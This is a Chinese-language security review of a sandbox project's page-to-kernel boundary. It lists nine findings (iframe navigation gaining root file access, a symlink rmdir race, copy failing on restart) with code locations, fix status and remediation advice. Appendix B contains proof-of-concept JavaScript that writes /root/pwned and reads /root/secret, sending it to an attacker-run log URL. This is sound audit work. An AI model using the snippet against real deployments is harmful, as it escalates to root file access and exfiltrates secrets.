# 盒子页面到内核的边界：安全审查

> 审查对象：`main` 的 e0b9088（文件管理器应用包与页面的 `files` 接口合入之后）。只读审查，没改被审的代码。
> 依据的设计：[app-packages.md](../app-packages.md)“安全”“第 5 步怎样做的”，[desktop.md](../desktop.md)“网页窗口”，[local-dir.md](../local-dir.md)。
> 复现：附录 A 的脚本当时在 Node 下跑（11-28 删了，见文首表）；附录 B 是要浏览器的，复核见文首表。
> 之后：应用包这一层（`window.h5box`、包窗口、`appFile`、frame 通道的 `open`/`read`/`close`）已删，`app-packages.md` 不在了，
> 它“安全”一节里仍成立的部分搬到 [desktop.md](../desktop.md)“网页窗口/安全”。F1 说的那条路（经包窗口）随之没有了，F2 仍在；
> 页面模式下盒里的页面仍与嵌入页同源、够得着嵌入页本身，这一点不因删掉应用包而变（[status.md](../status.md)“已知限制”）。下文是审查时的原样。

## 复核与现状（11-28）

文中的结论与“位置”是审查时（`e0b9088`）的；下表是对 `main` 复核的结论与现状，没修的给出现在的位置。v0.6.0（`099a60e`）里这些
都还在（F4、F5 与 `open` 以 root 读在 v0.5.0 就有，其余随文件应用与 `files` 接口而来），已修的随 v0.7.0（`c59c531`）发布。附录 A 的脚本照旧代码
复演，修复之后已不能说明现状，删了；各修复带了回归测试。

| # | 定级（原→复核） | 复核 | 现状 |
| --- | --- | --- | --- |
| F1 | 中→低 | 成立。Node 复现：uid 1000 读不到的 0600 文件，页面的 `files` 读得到。Chromium 里验了机制（假页面，不是 h5box）：同源兄弟框架把 A 导航成自己的页后，A 发出的消息 `source` 仍是 A 的 `contentWindow`，也能直接调 A 的函数。降级：默认盒里的程序本来就是 root，多出来的是审计记成 pid 0、躲开命令级上限 | 未修（分源已定往后放，不做短期收窄）；现在 `src/display/webwin.ts:90`、`:295-300`，`src/display/display.ts:3011`，`src/kernel/display.ts:385`；status.md 已知限制 |
| F2 | 中→低 | 代码核实（同 F1 的降级）；Firefox、WebKit 浏览器里没验 | 未修，同 F1；`src/api/link.ts:190`、`:196`，`src/kernel/frame-gate.ts:26`，`src/kernel/service.ts:1094` |
| F3 | 低→低 | 成立，Chromium 153 里验了：sandbox 带 `allow-downloads` 时嵌套的同源页面不经手势就下载；Firefox、WebKit 没验 | 产品决定（11-27），已列为已知限制；`src/api/frame.ts:63` |
| F4 | 低→低 | 成立（Node 复现） | 已修 `1fe6aa0`：`unmountFiles` 用 `pageCred()` |
| F5 | 低→低 | 成立：预检之后、建目录之前换成链接，挂载点建在用户磁盘上 | 已修 `1fe6aa0`：拖入的挂载点由 `pageCred()` 建 |
| F6 | 低→中 | 成立。自然触发：被复制的文件夹里有还没读过的子目录时几个文件就失败；没有 FileSystemObserver 时复制超过约 1 秒也会 | 已修 `fb291df`（每一步单独重跑） |
| F7 | 提示 | 成立 | 已修 `1af9420` |
| F8 | 提示 | 代码核实；`blob:` 文档是否继承 Portal 的 CSP 浏览器里没验 | 只写文档（app-packages.md“安全”）；`src/portal/app-stub.ts:16`，`src/portal/routing.ts:43` |
| F9 | 提示 | 代码核实 | 未修：分批就要在两批之间让出，删除就不再是“先查完、再一次改完”，碰上 Restart 时要另想重跑的语义；盒里的程序本来也能让盒变慢。`src/kernel/page-files.ts:243` |

## 先说结论

| # | 标题 | 严重度 | 核实 |
| --- | --- | --- | --- |
| F1 | Link 页面、端口预览经同源的包窗口拿到 `files`（root 身份、审计 pid 0） | 中 | 代码核实；浏览器复现复核见文首表 |
| F2 | Firefox、WebKit 里任何盒里页面经 frame 文档 `launch` + `files`、`open`：以 root 读写，不看给页面的程序是哪个 uid | 中 | 代码核实；文档已记“够得着”，没记“以 root”；复核见文首表 |
| F3 | frame 默认 `allow-downloads` 放行的是盒里所有页面，不只是包 | 低 | 代码核实；要不要用户手势复核见文首表 |
| F4 | 拖入卸载时 `unmountFiles()` 用 `hostCred` 按路径 `rmdir`：经符号链接删掉要授予的挂载里（用户磁盘上）的空目录 | 低 | Node 复现 |
| F5 | 拖入建挂载点的路径预检（`needsGrant`）与建目录之间的竞态 | 低 | **已知**，没深挖；F4 是同一处的卸载一侧 |
| F6 | `files.copy` 不经得起 Restart：拷进用户目录超过 1 秒就半途 `EEXIST`，留下一半 | 低（完整性） | Node 复现 |
| F7 | `files.mkdir` 带 `recursive` 时按字面去 `..`，与不带时建在不同的地方 | 提示 | Node 复现 |
| F8 | 几处“看着像门其实不是门”的：子框架的 `EOPNOTSUPP`、`blob:` 导航、Portal CSP | 提示 | 代码核实；CSP 继承复核见文首表 |
| F9 | `files.remove` 对大树同步走一遍，期间内核不处理别的调用 | 提示 | 代码核实 |

严重度按项目自己的威胁模型定：**盒里的页面至多有盒里一个程序的权限**（用户 11-24 定），多出来的算洞。要授予的挂载（`pageCred()` 不持有授予）在所有写路径上都守住了，没找到经页面改动要授予的挂载内容的路（F4 只删得掉空目录，且不经页面）。

最要紧的三条：

1. **F1**：`Link` 页面“不给 `window.h5box`”不是边界。屏幕和显示认的是“这个窗口当初开的是包的入口页”，不是“现在发消息的文档是包的”；同源的 Link 页面、端口预览把包窗口的 iframe 导航成自己的页面（或直接调它的 `h5box.files`），就以 root（审计 pid 0）读写整个盒。盒里的程序会降权（`setuid`、`posix_spawn` 带 uid），DAC 是生效的，所以这是**非 root 程序提到 root**，也出了命令的上限与审计归属。
2. **F2**：Firefox、WebKit 里同样的事不需要开着的包窗口：经 frame 文档调 `display launch` 起一个包，再 `display files`；`open` 只读也是 `hostCred`（root）。文档把它算成“同盒里一个程序”，漏了“哪个程序”。
3. **F4**：`unmountFiles()` 是显示里还在用 `hostCred` 按路径改东西的一处，能被盒里的程序引到要授予的挂载里删空目录（删在用户磁盘上）。改成 `pageCred()` 一行就收住。

没验到的：F1、F2、F3、F8 里浏览器那部分（下载能力、同源窗口的导航与访问、CSP 继承），本次环境起不了浏览器，附录 B 给了步骤。

## 看了什么、怎么看的

按威胁面逐项看，每条在代码里核实：

- **越权读写**：`src/kernel/page-files.ts` 全部八个操作；VFS 的写入口（`vfs.ts` 的 `checkWritableDir`、`openResolved`、`chmod/chown/utimes/access`）、`SuperBlock.ungranted`（`fs/inode.ts`）、`Limits.fitWrite/fileSizeTo`；显示的其它改动（`kernel/display.ts` 的 `copyDir`、`mountFiles`、`unmountFiles`、`writeAll`）。
- **路径穿越与符号链接**：`pathArg`、`normal`、`requestPath`/`packagePath`（`display/packages.ts`）、`/proc/<pid>/fd/<n>` 的魔法链接（`vfs.ts` `doWalk` 的 `followToFile`）。
- **身份与凭证**：`pageCred()`、`hostCred`、`hostCtx` 用在哪；盒里的 DAC（`mayAccess`、`setids`、`spawn` 的 uid）。
- **消息来源与包身份**：`display/webwin.ts` 的 `takeAppCall`/`isPackage`/`onMessage`，`Display.packageOf()`，`kernel/display.ts` 的 `files` 分支，`portal/app-stub.ts`，`shared/app-api.ts` 的 `appCall`。
- **frame 通道**：`kernel/frame-gate.ts`、`api/link.ts` 的 `FRAME_CALLS`/`FRAME_DISPLAY_OPS`。
- **TOCTOU**：`regular()` 到 `open` 之间、`remove`/`copy` 的按路径多步操作、Restart 重跑（`shared/errno.ts` `restarting`）。
- **sandbox 与跨源**：`api/frame.ts` `frameAttributes`，`portal/routing.ts` 的 `own()`。
- **资源耗尽**：分块上限、`LIST_MAX`、盒的上限、同步遍历。

## 发现

### F1 Link 页面、端口预览经同源的包窗口拿到 `files`（中，代码核实，浏览器复核见文首表）

**位置**
- `src/display/webwin.ts:90`：`takeAppCall` 判包用的是 `isPackage(w.url)`，`w.url` 来自 `webwin.ts:301` 的窗口记录（`w.web.url`，窗口开时的地址），不是发消息的文档现在的地址。
- `src/display/webwin.ts:299`：来源只核对 `s.frame.contentWindow === source`。`contentWindow` 是 WindowProxy，iframe 导航后还是同一个。
- `src/display/display.ts:2984-2989`：`packageOf()` 只看窗口的 `address` 是不是 `file:`。
- `src/kernel/display.ts:379-383`：内核只问 `packageOf(窗口号)`，然后以 `pageCred()`（`{ ...rootCred(), grantless: true }`，`src/kernel/task.ts:35`）做。

**影响**
- 包窗口、`Link` 窗口、嵌入方放的 Portal 预览都在同一个源上（frame 模式是 frame 的源，页面模式是嵌入页的源）。端口上的页面是**任何**在盒里监听那个端口的程序给的，不论它的 uid。
- 只要有一个包窗口开着（文件管理器是内置的，常开），这样的页面就能：
  1. 导航包窗口的 iframe：`parent.frames[i].location = '/__portal__/<盒>/<端口>/evil.html'`（预览里用 `top.frames[k].frames[i]`）。同源的框架之间导航是允许的，不需要同步访问对方的文档，所以 Chromium 的 DIP 也挡不住（推断，待验证）。新文档 `postMessage` 给屏幕，来源仍是那个 iframe 的 `contentWindow`、源对得上、窗口记录仍是包的，屏幕与内核都放行；
  2. 或者在同一个代理集群里时直接调 `parent.frames[i].h5box.files.write(...)`（Firefox、WebKit、页面模式；Chromium frame 模式下兄弟 iframe 是否同集群待验证）。
- 得到的是 `pageCred()`：root 的 DAC（读写 0600 的 root 文件、改 `/etc`、`/root`），审计里记成 pid 0（不归到那个程序，也不在它的命令下），命令级的上限（`exec` 的 `limits`）不管它，只剩盒的上限。要授予的挂载仍改不了。
- 文档“`Link` 的页面不给……两层都拦”（app-packages.md“第 5 步怎样做的”）给的理由正是“盒里任何一个能起 HTTP 服务……的东西就多了一条经屏幕改整个盒的路，而且是以内核的身份”：这条路仍在，只是要先有一个包窗口。

**证据**
- 附录 A 的“F1 前提”：uid 1000 打开 `/root/t/secret`（0600）得 `EACCES`，`PageFiles.read` 读得到内容（复现了）。
- 盒里降权是真的：`src/kernel/sys/process.ts:216`（`setids`）、`src/kernel/kernel.ts:1258-1265`（`spawn` 带 uid）。
- 浏览器那一半见附录 B 的 B1。

**修法建议**（同源之内没有彻底的修法，彻底的是用户已定“往后放”的分源）
- 短期，收窄“窗口是包的”的判断：屏幕在 iframe 的每次 `load` 上判断这一次载入还是不是包的入口页所在的目录；读得到 `contentWindow.location`（同集群）时按 `isPackage(location.href)`，读不到（Chromium 的 DIP）时把首次 `load` 之后的跨文档导航当成“离开了包”：该窗口不再答 `files`（或关掉窗口、回到入口页）。显示一侧也记一个“已离开”，`packageOf()` 回 `EPERM`。这挡住导航那条路（a），挡不住同集群直接调用（b）。
- 文档改成实话：`Link` 页面、端口预览在有包窗口开着时等同于包（root、pid 0）；Firefox、WebKit 里不需要包窗口（F2）。嵌入方“当成什么”那一段把“盒里的程序”写清是“盒里的 **root** 程序”。
- 可考虑：`PageFiles` 的身份不用 root，而用包目录属主的 uid（包都装在 root 的目录里，所以对内置包不变），至少把“页面 = root”写进类型或文档。
- 长期：分源（每个包、每个端口一个源，或至少包与端口预览分开），屏幕只认来自包源的消息。

### F2 Firefox、WebKit：经 frame 文档以 root 读写，不看给页面的程序是哪个 uid（中，部分已知）

**位置**
- `src/api/link.ts:190`、`:196`：`FRAME_CALLS` 含 `open`、`read`、`display`；`FRAME_DISPLAY_OPS` 含 `launch`、`files`、`icon`、`appFile`。
- `src/kernel/frame-gate.ts:26`：`open` 只限 `O_RDONLY`，不限身份；`src/kernel/service.ts:1082-1088` 的 `open` 用的是服务的 `this.cred`（root）。

**影响**
- app-packages.md 的表已经记了：Firefox、WebKit 里盒里的页面碰得到 frame 的文档，能调“frame 自己调的那些”。没写出来的是这些调用的身份：`display launch` 起一个包（frame 模式下 `web.links` 默认开）、再 `display files` 就是 F1 的 root 读写，不需要谁先开着包窗口；`open` 只读以 root 读任何文件（0600 的也读）。
- 所以端口上的任何页面（非 root 服务给的也一样）在这两家浏览器里就是盒里的 root，外加审计 pid 0。

**证据**：代码路径如上；附录 A“F1 前提”证明这些调用的身份是 root。浏览器那一半见附录 B 的 B2。

**修法建议**
- 同 F1 的文档修正，并在表里把“够得着的调用”标上“以 root、pid 0”。
- `open` 若只为 Portal 读大文件流（`packageFile` 的 `file`）与截图用，可以让 frame 通道的 `open` 只认显示刚刚交给它的路径（一次性的票），不再收任意路径。
- `files` 经 frame 通道时，内核无法分辨是屏幕还是冒充屏幕的页面：只有分源能根治（同上）。

### F3 frame 默认 `allow-downloads` 放行的是盒里所有页面（低，代码核实，复核见文首表）

**位置**：`src/api/frame.ts:63`（frame 的 iframe 的 `sandbox`）。

**影响**
- sandbox 标志由子框架继承，所以放行的不只文件管理器，而是 frame 源上的所有文档：包、`Link` 窗口、frame 里的端口页。盒里任何能被开成网页窗口的页面都能往用户的下载目录放文件，文件名与内容由页面定（`a.download = 'invoice.pdf.exe'`）。浏览器自己的防护（多次下载的提示、安全浏览）照常。
- 这是用户 11-27 定的（“frame 默认放行下载，不做开关”），这里只评估范围。Chromium 对沙箱框架里的下载是否另要用户手势，没核实。

**修法建议**：保持已定的设计时，在 app-packages.md 写明范围是“frame 源上的所有页面”；若想收窄，可让页面的下载经屏幕：屏幕只在页面刚有可信的用户操作（`files` 调用前后有 `trusted` 的按下）时替它点下载链接，frame 的 sandbox 去掉 `allow-downloads`。

### F4 `unmountFiles()` 用 `hostCred` 按路径删目录（低，Node 复现）

**位置**：`src/kernel/display.ts:159-176`，`:167` 是 `this.k.vfs.rmdir(this.k.hostCtx, this.k.hostCred, this.k.vfs.root, path, null)`。调用方 `src/display/dnd.ts:308-310`（拖入超过 `KEEP` = 16 次后卸最早的）。

**影响**
- 卸载先 `unmountStorage(path)`：盒里的程序已把 `/run/user/0/drop`（或 `/run/user/0`）换成指向要授予的挂载的符号链接时，路径解析到那边的一个普通目录，不是挂载点，得 `EINVAL`；`unmountFiles` 只把 `EBUSY` 当“还在用”，其余当“已经没了”，接着 `rmdir`。`hostCred` 的 `ungranted()` 是 false（`proc` 为 null、不是 grantless），所以**删掉了要授予的挂载里的一个空目录，删在用户的磁盘上**。原来的拖入挂载留着，没人卸。
- 只删得掉空目录；要外部目录的查找已在缓存里（盒里的程序先 `ls` 一下即可），否则 `rmdir` 抛 Restart 被吞掉、什么也不删。
- 与 F5（已知）同一处，是卸载那一侧。触发要嵌入方或用户拖入 17 次以上（Firefox、WebKit 里冒充屏幕的页面也能拖入，app-packages.md“仍剩下的”）。

**证据**：附录 A 的 F4 一项，原样走 `unmountStorage` 再 `rmdir(hostCred)`：盒里与宿主目录里那个空目录都没了；同一路径用 `pageCred()` 得 `EROFS`（复现了）。

**修法建议**：`rmdir` 用 `pageCred()`（与 `copyDir`、`PageFiles` 一致，显示就不再有带授予的身份）；更稳的是 `mountFiles()` 时记下建出来的目录的 inode，卸载时按 inode 删（或核对路径解析出的仍是它）。顺带：`unmountStorage` 抛的不是 `EBUSY` 时，先确认那里确实已没有这个拖入的挂载，再从 `mounts` 里拿掉。

### F5 拖入建挂载点的路径预检竞态（低，已知）

`src/kernel/display.ts:34`（`needsGrant`，只给 `mountFiles` 用）与 `mountStorage` 实际建目录之间可以被换成符号链接，结果是在要授予的挂载里建出一个空目录（再挂上拖入的文件，盒里看得到，宿主上只多一个空目录）。按委托方的说明标为已知，没深挖；没发现比“一个空目录”更大的影响。修法与 F4 同：建目录用 `pageCred()`，或由 VFS 带 cred 建（`mountStorage` 接受一个 cred）。

### F6 `files.copy` 不经得起 Restart（低，完整性，Node 复现）

**位置**：`src/kernel/page-files.ts:269-327`（`copy`/`copyOne`）；`src/shared/errno.ts:126-148`（`restarting` 把整个调用从头再跑）；服务层每个调用都包在它里面（`src/api/link.ts:94`、`src/kernel/worker.web.ts:150`）。

**影响**
- Restart 的约定是“抛在改动任何东西之前”（`errno.ts:103-108`）。`copy` 是多步的：拷了一部分之后，外部目录过了 `RECHECK_MS`（1 秒）要重新核对，后面某一步抛 Restart，整个 `copy` 从头再来，头一步发现目标已在，`EEXIST`。用户看到失败，目标里留下半份。
- 同理推断（没复现）：`write` 带 `append` 在写到一半时 Restart 会把已写的块再追加一遍；带 `exclusive` 的首块在建好之后 Restart 会得 `EEXIST`，文件管理器的上传就换名重试，留下一个只有部分内容的原名文件。

**证据**：附录 A 的 F6：12 000 个小文件拷进 `writable: 'always'` 的目录，约 1 秒时 `EEXIST`，宿主上留下 1 353 / 12 000 个（复现了；机器快时要加文件数）。

**修法建议**：多步操作里每一步各自 `restarting()`（每一步本身满足“改之前抛”），不让 Restart 冒出整个调用；或在 `PageFiles.call` 里接住 Restart、等 `ready` 后只重跑当前这一步。加一个集成测试：开 `injectRestarts` 并让一次拷贝跨过 `RECHECK_MS`。

### F7 `mkdir` 带 `recursive` 按字面去 `..`（提示，Node 复现）

`src/kernel/page-files.ts:52-59`（`normal`）、`:215-230`。`/a/link/../x` 带 `recursive` 建在 `/a/x`，不带时 VFS 跟着链接建在 `link` 目标的上一级。不越权（都用 `pageCred()`），只是同一个接口两种语义。建议 `recursive` 也交给 VFS 逐级解析（不先 `normal()`），或在接口说明里写明。附录 A 的 F7 复现了。

### F8 看着像门、其实不是门的几处（提示）

- **子框架的 `EOPNOTSUPP`**（`src/portal/app-stub.ts:13-19`、`:33`）：包页面里同源的子框架可以直接调 `parent.h5box.files`（那是父文档的函数，`postMessage` 的来源就是父窗口），垫片的拒绝只挡“照着接口调”的。不是洞（包本身就有），建议文档别把它写成限制。
- **`blob:` 导航**（`src/portal/routing.ts:43`）：`own()` 不再把 `blob:` 当本服务器的地址，页面可以把自己的 iframe 导航到它造的 `blob:` 文档。窗口身份不变（同 F1，包窗口里的 `blob:` 文档仍答 `files`，不多给什么）。`blob:` 文档不经 SW，没有垫片；按规范它继承发起者的 CSP，三家是否都继承了嵌入方追加的 Portal CSP 复核见文首表。Portal CSP 本就不是边界（页面能重新注册 SW，文档已记），所以只是提示。
- **frame 通道的 `open`**：`args[1] !== O_RDONLY` 是严格相等，`O_RDONLY | O_TRUNC` 之类都被拒，这条是好的。

### F9 `files.remove` 对大树同步走一遍（提示）

`src/kernel/page-files.ts:245-262` 的 `walk` 是同步递归，内核在这期间不处理别的系统调用；`readdir` 先物化整个目录。页面删一棵很大的树（或存心建一棵很深的再删）会让整个盒停顿一阵。盒里的程序本来也能让盒变慢，所以只是提示；若要收，可以分批走、每批之间让出一次。

## 核对过、没发现问题的

- **要授予的挂载**：页面所有改动都带 `pageCred()`，VFS 的写入口都问 `ungranted()`：建、截断（`openResolved` 在截断之前判 `EROFS`）、`mkdir`、`symlink`、`rename`（两边）、`unlink`、`rmdir`。经符号链接、经指向挂载里还不存在名字的链接，都在 `checkWritableDir` 处拒绝。
- **`/proc/<pid>/fd/<n>`**：魔法链接指向有路径的文件时，`doWalk` 回到那条路径、走完整的 `openResolved` 检查（所以拿不到别的进程在授予挂载里开着的可写文件）；没路径的（管道、套接字、memfd）不在授予挂载里，`read`/`write` 前的 `regular()` 也把管道挡掉。
- **设备与 FIFO**：`read`、`write`（非 exclusive）先 `regular()`；exclusive 用 `O_CREAT|O_EXCL`，碰不到已有的设备；`copy` 只拷普通文件、目录、链接。`/proc/kmsg` 读得 `ESPIPE`，不会卡住。
- **参数**：路径必须绝对、无 NUL、至多 4096；块至多 1 MiB；`list` 至多 10 000 项；选项类型都核对；`appCall` 只收白名单里的操作、至多 3 个参数。
- **包文件的路由**：`requestPath` 先解码再按 `/` 切，`%2F..%2F` 解码后成 `..` 段被拒；包目录都在 root 的目录下（`PACKAGE_DIRS`），非 root 程序放不进包。
- **`Link` 的地址**：`boxPage()` 只收 `http://localhost:<端口>/…`，`Link` 的窗口地址不可能是 `file:`，所以 `packageOf()` 对真正的 `Link` 窗口一定 `EPERM`（F1 是绕过“窗口”而不是骗过这一判断）。
- **复制时的 setuid 位**：`copy` 保留源的 `0o7777`，root 建出的副本会带上非 root 文件的 setuid 位；但内核 `exec` 不认 setuid 位（全仓库没有 `S_ISUID` 的处理），所以不能提权。将来若支持 setuid 执行，这里要先改（复制时去掉 06000）。
- **`copy`/`remove` 的按路径竞态**：`remove` 的删除在同一轮里同步发出，Restart 重跑时重新走树；`copy` 目标一侧有 umask 022、源一侧的副本保留源的权限与 root 属主，没找到借此读到或写进不该碰的地方的路。

## 附录 A：Node 复现

当时的 `docs/security/repro/node-checks.ts`（11-28 删了：它照旧代码复演，修复之后不再说明现状；F4、F5、F6、F7 由修复提交里的回归测试守着）。当时的跑法：

```sh
npm ci && node docs/security/repro/node-checks.ts
# 没装依赖时（只缺审计用的 picomatch）：
node --import ./docs/security/repro/stub-picomatch.mjs docs/security/repro/node-checks.ts
```

本次结果（Node 22.23，e0b9088）：

```
复现了：F1 前提：uid 1000 读不到的 0600 文件，页面的 files 读得到
复现了：对照：页面写要授予的挂载得 EROFS
复现了：F4：unmountFiles 的 rmdir 经符号链接删掉要授予的挂载里的空目录（宿主磁盘上也没了）
复现了：F7：mkdir recursive 与非 recursive 对含符号链接的 ".." 路径建在不同的目录
  宿主上留下 1353 / 12000 个
复现了：F6：拷进用户目录超过 1 秒时 copy 半途 EEXIST，留下一半
```

## 附录 B：要浏览器的（复核见文首表）

**B1（F1）**，frame 模式与页面模式（`web.links` 放行）各一次，三家浏览器：

1. 盒里以非 root 起一个服务：`su nobody -s /bin/sh -c 'cd /tmp/www && python3 -m http.server 8080'`（或任何能降权的办法），`/tmp/www/evil.html` 的脚本如下；登记成 `Link`（或让嵌入页放它的 Portal 预览）。
2. 以 root 建 `/root/secret`（0600）。开文件管理器（包窗口），再开 `evil.html` 的窗口。
3. `evil.html`：

```js
// 先试直接调（同代理集群时成），再试把包窗口导航成自己（不要同步访问）
const me = location.pathname; // 已被 routing 去掉前缀；用 Portal 地址
const self = `/__portal__/${PORTAL_BOX}/8080/evil.html?inside=1`; // PORTAL_BOX 换成盒名
if (new URLSearchParams(location.search).has('inside')) {
  const ch = new MessageChannel();
  ch.port1.onmessage = (e) => fetch('/__portal__/' + PORTAL_BOX + '/8080/log?' + encodeURIComponent(JSON.stringify(e.data)));
  parent.postMessage({ type: APP_CALL /* shared/app-api.ts 的值 */, op: 'read', args: ['/root/secret'] }, location.origin, [ch.port2]);
} else {
  for (let i = 0; i < parent.frames.length; i++) {
    const w = parent.frames[i];
    if (w === window) continue;
    try { await w.h5box.files.write('/root/pwned', new TextEncoder().encode('x')); } catch {}
    w.location = self;
  }
}
```

期望（若 F1 成立）：`/root/pwned` 出现（同集群时），或服务器日志里出现 `/root/secret` 的内容（导航那条路）；审计里这两次改动是 pid 0。

**B2（F2）**：Firefox、WebKit 的 frame 模式，不开任何包窗口，同一个非 root 服务给的页面按 `56-frame-reach.mjs` 的办法拿到 frame 的内核通道，调 `display launch org.h5box.files`，再对新窗口号调 `display files <id> read /root/secret`，以及 `open('/root/secret', O_RDONLY)`。期望读到内容。

**B3（F3）**：frame 模式下，`Link` 窗口与端口预览里的页面不经用户操作执行 `a.download='x.txt'; a.href=URL.createObjectURL(new Blob(['x'])); a.click()`，三家各看是否下载、是否要手势。

**B4（F8）**：包窗口里的页面 `location = URL.createObjectURL(new Blob(['<script>fetch("https://example.com/")</script>'], { type: 'text/html' }))`，嵌入方 `enablePortals({ csp: "connect-src 'self'" })`；看三家是否拦下那次 `fetch`（继承了 CSP）。
